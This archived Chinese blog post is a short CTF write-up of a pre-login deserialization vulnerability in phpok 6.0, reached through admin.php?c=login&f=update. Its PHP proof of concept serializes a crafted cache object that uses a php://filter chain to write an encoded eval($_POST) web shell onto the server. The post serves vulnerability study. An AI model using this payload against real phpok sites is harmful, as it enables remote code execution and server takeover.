---
title: phpok6.0-前台反序列化漏洞getshell
author: Suanve
blog_name: Suanve - Blog
blog_url: https://susec.me/
source_url: https://susec.me/2022/03/13/phpok6-0-%E5%89%8D%E5%8F%B0%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E6%BC%8F%E6%B4%9Egetshell
published_at: '2022-03-13'
archived_at: '2026-12-29'
category: 04-vuln-research
tags: []
summary: 0x0 前言这两天来杭州打西湖论剑了，一个低版本的phpok一个高版本的phpok 低版本nday通了 高版本一直没审计出来 今天上午在安恒大厦听了讲解 主办方说不公开了 但是有人做出来了 互联网上很快就会有题解了。 看到了poc大概的样子
  回合肥路上调了一下
license: 版权归原作者所有
content_hash: sha256:d94ada6f851b6ebe9792a19c8e6316e579c62db72b89238761c3d55ab6bd3b39
---

> **原文标题**：phpok6.0-前台反序列化漏洞getshell
> **作者 / 博客**：Suanve（[Suanve - Blog](https://susec.me/)）
> **原文链接**：<https://susec.me/2022/03/13/phpok6-0-%E5%89%8D%E5%8F%B0%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E6%BC%8F%E6%B4%9Egetshell>
> **发布日期**：2022-03-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

2022-03-13发表2022-03-13更新3 分钟读完 (大约473个字)0次访问

### 0x0 前言

这两天来杭州打西湖论剑了，一个低版本的phpok一个高版本的phpok

低版本nday通了 高版本一直没审计出来

今天上午在安恒大厦听了讲解

主办方说不公开了 但是有人做出来了 互联网上很快就会有题解了。

看到了poc大概的样子 回合肥路上调了一下

### 0x1 避坑

最新版的phpok直接搭建跑不起来 可能是因为我mac？

![image-20220313140049902](./images/01.webp)

复现的师傅们可以把这里注释一下（我懒 不想找原因

### 0x2 思路

大概看了一下逻辑 这个框架 `c`是控制器 `f`是方法 代码都在`framework` 文件夹下面，如图

![image-20220313140213877](./images/02.webp)

`framework/admin/login_control.php`的 `index_f`方法 对应的url就是

`/admin.php?c=login&f=index`

主办方那个url我看到了 是`admin.php?c=login&f=update` 跟进去看了一眼代码

![image-20220313140402574](./images/03.webp)

可疑点就在decode

跟进发现反序列化

![image-20220313140442286](./images/04.webp)

。。。简单的有点离谱

还是吃了习惯看前台控制器的亏….

以后多细心点吧

（此处响起了k👴👴r的声音：你为什么不会？还不是因为你菜

### 0x3 poc

把token和file对应的文件复制过来

```php
<?php

require  "./token.php";
require  "./file.php";

class cache{
    protected $key_id='suanve';
    protected $key_list='aaaaaIDw/cGhwIGV2YWwoJF9QT1NUW29zd29yZF0pOz8+';
    protected $folder='php://filter/write=string.strip_tags|convert.base64-decode/resource=';
}
//echo base64_encode(serialize(new cache()));

$token = new token_lib();
$file = new file_lib();
$keyid = $file->cat("./index.php");
$token->keyid($keyid);

echo $token->encode(new cache());
```

![image-20220313140623792](./images/05.webp)

上车的时候掏电脑开始看的,写好这篇博客到丽水站了….
比赛的时候我可是审到早上3点啊….

phpok6.0-前台反序列化漏洞getshell

<https://susec.me/2022/03/13/phpok6-0-前台反序列化漏洞getshell/>

###### 作者

Suanve

###### 发布于

2022-03-13

###### 更新于

2022-03-13

###### 许可协议
